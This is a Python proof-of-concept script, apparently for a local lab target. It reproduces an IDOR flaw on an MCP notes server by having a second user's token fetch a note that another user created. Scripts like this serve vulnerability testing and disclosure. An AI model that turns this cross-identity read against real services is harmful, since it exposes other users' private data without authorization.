"""Reproduce the cross-identity read on the local IDOR notes target.

user_a (token_A) creates a note; user_b (token_B) then asks for it by id.
Prints "IDOR REPRODUCED" when user_b receives user_a's content.
"""

from __future__ import annotations

import argparse
import asyncio
import json
import sys
from dataclasses import dataclass
from typing import Any

import httpx2
from mcp.client import Client
from mcp.client.streamable_http import streamable_http_client

DEFAULT_URL = "http://127.0.0.1:8765/mcp"
SECRET = "A-secret"


@dataclass(frozen=True)
class ReproResult:
    reproduced: bool
    note_id: str | None
    detail: str


def _payload(result: Any) -> dict[str, Any]:
    """Return a tool result's JSON object, or raise with the server's message."""
    texts = [getattr(item, "text", "") for item in result.content]
    if result.is_error:
        raise RuntimeError("tool error: " + " ".join(texts))
    if isinstance(result.structured_content, dict):
        return result.structured_content
    return json.loads(texts[0])


async def call_as(url: str, token: str, tool: str, args: dict[str, Any]) -> Any:
    """Open one MCP session with this bearer token and call one tool."""
    headers = {"Authorization": f"Bearer {token}"}
    async with httpx2.AsyncClient(headers=headers, timeout=10) as http:
        transport = streamable_http_client(url, http_client=http)
        async with Client(transport) as client:
            return await client.call_tool(tool, args)


async def reproduce(url: str = DEFAULT_URL) -> ReproResult:
    try:
        created = _payload(
            await call_as(url, "token_A", "create_note", {"content": SECRET})
        )
        note_id = str(created["note_id"])
    except Exception as exc:  # report, do not crash the demo
        return ReproResult(False, None, f"user_a could not create a note: {exc!r}")

    try:
        fetched = _payload(
            await call_as(url, "token_B", "get_note", {"note_id": note_id})
        )
    except Exception as exc:
        return ReproResult(False, note_id, f"user_b's get_note failed: {exc!r}")

    if fetched.get("content") == SECRET:
        return ReproResult(True, note_id, f"user_b read user_a's {note_id}: {fetched}")
    return ReproResult(False, note_id, f"user_b got unexpected content: {fetched}")


def main() -> int:
    parser = argparse.ArgumentParser(description="Reproduce IDOR on the notes target")
    parser.add_argument("--url", default=DEFAULT_URL)
    args = parser.parse_args()
    result = asyncio.run(reproduce(args.url))
    print(f"[A] token_A create_note({SECRET!r}) -> note_id={result.note_id}")
    print(f"[B] token_B get_note({result.note_id!r}) -> {result.detail}")
    if result.reproduced:
        print("IDOR REPRODUCED")
        return 0
    print(f"IDOR NOT REPRODUCED: {result.detail}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
